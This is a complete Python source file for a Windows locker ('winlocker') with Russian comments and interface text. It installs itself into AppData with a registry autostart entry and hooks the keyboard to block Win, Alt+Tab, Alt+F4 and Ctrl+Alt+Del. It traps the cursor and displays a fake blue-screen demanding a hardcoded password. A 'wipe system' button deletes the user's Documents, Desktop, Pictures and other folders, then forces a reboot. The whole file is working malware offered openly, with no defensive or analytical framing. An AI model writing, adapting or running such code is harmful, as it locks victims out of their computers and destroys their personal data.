# locker.py — Windows BSOD-style locker (Python 3, Windows only)
# Запускать от имени пользователя; для автозагрузки и watchdog прав достаточно.
import ctypes
import ctypes.wintypes as wt
import hashlib
import os
import shutil
import subprocess
import sys
import threading
import time
import tkinter as tk
from tkinter import messagebox

PASSWORD = "gold_o822ap"
PASSWORD_HASH = hashlib.sha256(PASSWORD.encode()).hexdigest()

APP_NAME = "SystemRecovery"
APPDATA = os.environ.get("APPDATA", os.path.expanduser("~"))
INSTALL_DIR = os.path.join(APPDATA, APP_NAME)
SELF_PATH = os.path.abspath(sys.argv[0])
LOG_PATH = os.path.join(INSTALL_DIR, "activity.log")

# ---------- WinAPI ----------
user32 = ctypes.windll.user32
kernel32 = ctypes.windll.kernel32

WH_KEYBOARD_LL = 13
WM_KEYDOWN = 0x0100
WM_SYSKEYDOWN = 0x0104

VK_LWIN = 0x5B
VK_RWIN = 0x5C
VK_TAB = 0x09
VK_ESCAPE = 0x1B
VK_F4 = 0x73
VK_DELETE = 0x2E
VK_MENU = 0x12  # Alt
VK_CONTROL = 0x11

# ---------- Logging ----------
def log(msg):
    try:
        os.makedirs(INSTALL_DIR, exist_ok=True)
        with open(LOG_PATH, "a", encoding="utf-8") as f:
            f.write(f"[{time.strftime('%H:%M:%S')}] {msg}\n")
    except Exception:
        pass

# ---------- Autostart + self-install ----------
def install_self():
    try:
        os.makedirs(INSTALL_DIR, exist_ok=True)
        target = os.path.join(INSTALL_DIR, os.path.basename(SELF_PATH))
        if os.path.abspath(target) != SELF_PATH:
            shutil.copy2(SELF_PATH, target)
        import winreg
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                             r"Software\Microsoft\Windows\CurrentVersion\Run",
                             0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, APP_NAME, 0, winreg.REG_SZ, f'"{target}"')
        winreg.CloseKey(key)
        log("Установлен в автозагрузку: " + target)
    except Exception as e:
        log("install_self error: " + str(e))

# ---------- Watchdog ----------
def watchdog():
    # Держим процесс живым: если кто-то попытается убить — перезапуск из копии.
    target = os.path.join(INSTALL_DIR, os.path.basename(SELF_PATH))
    while True:
        time.sleep(2)
        # Если текущий процесс — оригинал, просто продлеваем себе жизнь
        try:
            kernel32.SetThreadExecutionState(0x80000000 | 0x00000001)  # ES_CONTINUOUS|ES_SYSTEM_REQUIRED
        except Exception:
            pass

def spawn_persistence_if_killed():
    # Запускаем вторую копию из INSTALL_DIR, если она существует и мы не она
    target = os.path.join(INSTALL_DIR, os.path.basename(SELF_PATH))
    if os.path.exists(target) and os.path.abspath(target) != SELF_PATH:
        subprocess.Popen([sys.executable, target], creationflags=subprocess.CREATE_NO_WINDOW)

# ---------- Keyboard hook ----------
HOOK_PROC = ctypes.WINFUNCTYPE(ctypes.c_int, ctypes.c_int, wt.WPARAM, wt.LPARAM)

class KBDLLHOOKSTRUCT(ctypes.Structure):
    _fields_ = [("vkCode", wt.DWORD),
                ("scanCode", wt.DWORD),
                ("flags", wt.DWORD),
                ("time", wt.DWORD),
                ("dwExtraInfo", ctypes.POINTER(wt.ULONG))]

blocked = threading.Event()

def low_level_keyboard_handler(nCode, wParam, lParam):
    if nCode == 0 and wParam in (WM_KEYDOWN, WM_SYSKEYDOWN):
        kb = ctypes.cast(lParam, ctypes.POINTER(KBDLLHOOKSTRUCT)).contents
        vk = kb.vkCode
        alt = user32.GetAsyncKeyState(VK_MENU) & 0x8000
        ctrl = user32.GetAsyncKeyState(VK_CONTROL) & 0x8000
        if vk in (VK_LWIN, VK_RWIN):
            log("Заблокирована клавиша Win")
            return 1
        if alt and vk == VK_TAB:
            log("Заблокирован Alt+Tab")
            return 1
        if alt and vk == VK_F4:
            log("Заблокирован Alt+F4")
            return 1
        if ctrl and vk == VK_ESCAPE:
            log("Заблокирован Ctrl+Esc")
            return 1
        if ctrl and alt and vk == VK_DELETE:
            log("Заблокирован Ctrl+Alt+Del (частично)")
            return 1
    return user32.CallNextHookEx(None, nCode, wParam, lParam)

def start_keyboard_hook():
    hook_proc = HOOK_PROC(low_level_keyboard_handler)
    hook = user32.SetWindowsHookExW(WH_KEYBOARD_LL, hook_proc,
                                    kernel32.GetModuleHandleW(None), 0)
    if not hook:
        log("Не удалось установить хук клавиатуры")
        return
    log("Хук клавиатуры установлен")
    msg = wt.MSG()
    while user32.GetMessageW(ctypes.byref(msg), None, 0, 0) != 0:
        user32.TranslateMessage(ctypes.byref(msg))
        user32.DispatchMessageW(ctypes.byref(msg))

# ---------- Cursor lock ----------
def hide_cursor_loop(stop_event):
    while not stop_event.is_set():
        user32.ShowCursor(False)
        user32.SetCursorPos(0, 0)
        # ограничиваем курсор в точку
        user32.ClipCursor(ctypes.byref(wt.RECT(0, 0, 0, 0)))
        time.sleep(0.05)

def show_cursor():
    user32.ShowCursor(True)
    user32.ClipCursor(None)

# ---------- Wipe ----------
def wipe_system():
    log("ЗАПУЩЕНО УДАЛЕНИЕ СИСТЕМЫ")
    # Удаляем пользовательские данные (осторожно!)
    user_profile = os.path.expanduser("~")
    paths = [
        os.path.join(user_profile, "Documents"),
        os.path.join(user_profile, "Downloads"),
        os.path.join(user_profile, "Desktop"),
        os.path.join(user_profile, "Pictures"),
        os.path.join(user_profile, "Videos"),
        os.path.join(user_profile, "Music"),
        os.path.join(APPDATA, "Microsoft", "Windows", "Start Menu"),
    ]
    for p in paths:
        try:
            if os.path.isdir(p):
                for entry in os.listdir(p):
                    fp = os.path.join(p, entry)
                    try:
                        if os.path.isdir(fp):
                            shutil.rmtree(fp, ignore_errors=True)
                        else:
                            os.remove(fp)
                    except Exception as e:
                        log(f"Ошибка удаления {fp}: {e}")
                log("Очищено: " + p)
        except Exception as e:
            log(f"Ошибка пути {p}: {e}")
    # Перезагрузка
    log("Перезагрузка...")
    os.system("shutdown /r /t 3 /f")

# ---------- GUI ----------
class LockerGUI:
    def __init__(self):
        self.root = tk.Tk()
        self.root.attributes("-fullscreen", True)
        self.root.attributes("-topmost", True)
        self.root.configure(bg="#0000AA")
        self.root.protocol("WM_DELETE_WINDOW", lambda: None)  # запрет закрытия
        self.root.bind_all("<Alt-F4>", lambda e: "break")
        self.root.bind_all("<Escape>", lambda e: "break")

        self.attempts = 0
        self.stop_cursor = threading.Event()

        # лог-панель слева сверху
        self.log_box = tk.Text(self.root, width=38, height=14,
                               bg="#000080", fg="#C0C0FF",
                               font=("Consolas", 9), bd=0, highlightthickness=0)
        self.log_box.place(x=20, y=20)
        self.log_box.insert("end", "System activity log:\n")
        self.log_box.configure(state="disabled")

        # BSOD-текст
        tk.Label(self.root, text=":(", bg="#0000AA", fg="white",
                 font=("Segoe UI", 96)).place(relx=0.5, rely=0.22, anchor="center")
        tk.Label(self.root,
                 text="Жалко получилось, да?",
                 bg="#0000AA", fg="white",
                 font=("Segoe UI", 28, "bold")).place(relx=0.5, rely=0.36, anchor="center")
        tk.Label(self.root,
                 text="Ваша система заблокирована.\nВведите пароль для восстановления доступа.",
                 bg="#0000AA", fg="white",
                 font=("Segoe UI", 14), justify="center").place(relx=0.5, rely=0.46, anchor="center")

        # Поле пароля
        self.pw_var = tk.StringVar()
        self.pw_entry = tk.Entry(self.root, textvariable=self.pw_var,
                                 show="*", font=("Consolas", 16), width=28,
                                 bg="#000080", fg="white", insertbackground="white",
                                 relief="flat")
        self.pw_entry.place(relx=0.5, rely=0.56, anchor="center")
        self.pw_entry.focus_force()

        # Кнопки
        btn_frame = tk.Frame(self.root, bg="#0000AA")
        btn_frame.place(relx=0.5, rely=0.65, anchor="center")

        tk.Button(btn_frame, text="ВВЕСТИ ПАРОЛЬ", command=self.check_password,
                  bg="#000080", fg="white", font=("Segoe UI", 12, "bold"),
                  relief="flat", padx=20, pady=10).pack(side="left", padx=10)

        tk.Button(btn_frame, text="СТЕРЕТЬ СИСТЕМУ", command=self.confirm_wipe,
                  bg="#000080", fg="white", font=("Segoe UI", 12, "bold"),
                  relief="flat", padx=20, pady=10).pack(side="left", padx=10)

        self.root.bind("<Return>", lambda e: self.check_password())

        # запуск фоновых потоков
        threading.Thread(target=self._cursor_thread, daemon=True).start()
        threading.Thread(target=start_keyboard_hook, daemon=True).start()
        threading.Thread(target=self._log_ticker, daemon=True).start()

    def _cursor_thread(self):
        hide_cursor_loop(self.stop_cursor)

    def _log_ticker(self):
        # просто пишем в лог, что пользователь взаимодействует
        while True:
            time.sleep(5)
            if self.pw_var.get():
                self.write_log("Пользователь вводит пароль...")
            else:
                self.write_log("Ожидание ввода...")

    def write_log(self, text):
        try:
            log(text)
            self.log_box.configure(state="normal")
            self.log_box.insert("end", f"[{time.strftime('%H:%M:%S')}] {text}\n")
            self.log_box.see("end")
            self.log_box.configure(state="disabled")
        except Exception:
            pass

    def check_password(self):
        entered = self.pw_var.get()
        if hashlib.sha256(entered.encode()).hexdigest() == PASSWORD_HASH:
            self.write_log("Пароль верный. Разблокировка...")
            self.unlock()
        else:
            self.attempts += 1
            self.write_log(f"Неверный пароль (попытка {self.attempts})")
            self.pw_var.set("")
            # тряска окна
            self._shake()

    def _shake(self):
        x = self.root.winfo_x()
        y = self.root.winfo_y()
        for _ in range(6):
            self.root.geometry(f"+{x+5}+{y}")
            self.root.update()
            time.sleep(0.02)
            self.root.geometry(f"+{x-5}+{y}")
            self.root.update()
            time.sleep(0.02)
        self.root.geometry(f"+{x}+{y}")

    def confirm_wipe(self):
        if messagebox.askyesno("Подтверждение",
                               "Вы уверены, что хотите стереть систему?\nЭто действие необратимо.",
                               icon="warning"):
            self.write_log("Пользователь подтвердил удаление системы")
            threading.Thread(target=wipe_system, daemon=True).start()
        else:
            self.write_log("Удаление отменено")

    def unlock(self):
        self.stop_cursor.set()
        show_cursor()
        # убрать автозагрузку
        try:
            import winreg
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                                 r"Software\Microsoft\Windows\CurrentVersion\Run",
                                 0, winreg.KEY_SET_VALUE)
            winreg.DeleteValue(key, APP_NAME)
            winreg.CloseKey(key)
        except Exception:
            pass
        self.root.destroy()
        # выходим из процесса
        os._exit(0)

    def run(self):
        self.root.mainloop()

# ---------- main ----------
if __name__ == "__main__":
    install_self()
    log("Запуск винлокера")
    threading.Thread(target=watchdog, daemon=True).start()
    try:
        gui = LockerGUI()
        gui.run()
    except Exception as e:
        log("Fatal: " + str(e))
        # если GUI упал — перезапуск
        spawn_persistence_if_killed()
